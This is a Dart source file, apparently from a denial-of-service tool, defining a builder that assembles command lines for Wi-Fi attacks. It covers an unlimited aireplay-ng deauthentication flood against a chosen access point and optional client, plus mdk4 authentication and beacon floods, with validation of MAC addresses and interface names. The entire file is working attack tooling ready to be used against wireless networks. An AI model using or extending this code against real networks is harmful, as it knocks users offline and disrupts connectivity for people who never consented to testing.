import 'package:dry_devil/core/result/result.dart';
import 'package:dry_devil/modules/dos/entities/dos_run_config.dart';
import 'package:dry_devil/modules/dos/services/command_builder/dos_argv_support.dart';
import 'package:dry_devil/modules/dos/services/command_builder/i_dos_argv_builder.dart';

/// Builds wireless invocations. Monitor mode is enabled by the service; this
/// builder only receives the interface that must be used (already monitor).
final class WirelessArgvBuilder implements IDosArgvBuilder {
  const WirelessArgvBuilder();

  @override
  Result<List<String>> build(DosRunConfig config) {
    return switch (config.techniqueId) {
      'deauth_flood' => _deauth(config),
      'auth_flood' => _auth(config),
      'beacon_flood' => _beacon(config),
      _ => DosArgvSupport.invalid('technique'),
    };
  }

  Result<List<String>> _deauth(DosRunConfig config) {
    final iface = _interface(config);
    if (iface == null) return DosArgvSupport.invalid('interface');

    final bssid = DosArgvSupport.stringParam(config, 'bssid');
    if (bssid == null || !DosArgvSupport.isUsableMac(bssid)) {
      return DosArgvSupport.invalid('bssid');
    }

    final client = DosArgvSupport.stringParam(config, 'client');
    if (client != null && !DosArgvSupport.isUsableMac(client)) {
      return DosArgvSupport.invalid('client');
    }

    final argv = <String>['aireplay-ng', '--deauth', '0', '-a', bssid];
    if (client != null) argv.addAll(['-c', client]);
    argv.add(iface);
    return Success<List<String>>(argv);
  }

  Result<List<String>> _auth(DosRunConfig config) {
    final iface = _interface(config);
    if (iface == null) return DosArgvSupport.invalid('interface');

    final bssid = DosArgvSupport.stringParam(config, 'bssid');
    if (bssid != null && !DosArgvSupport.isUsableMac(bssid)) {
      return DosArgvSupport.invalid('bssid');
    }

    final argv = <String>['mdk4', iface, 'a'];
    if (bssid != null) argv.addAll(['-a', bssid]);
    return Success<List<String>>(argv);
  }

  Result<List<String>> _beacon(DosRunConfig config) {
    final iface = _interface(config);
    if (iface == null) return DosArgvSupport.invalid('interface');
    return Success<List<String>>(['mdk4', iface, 'b']);
  }

  String? _interface(DosRunConfig config) {
    final iface = DosArgvSupport.stringParam(config, 'interface');
    if (iface == null || !DosArgvSupport.isInterface(iface)) return null;
    return iface;
  }
}
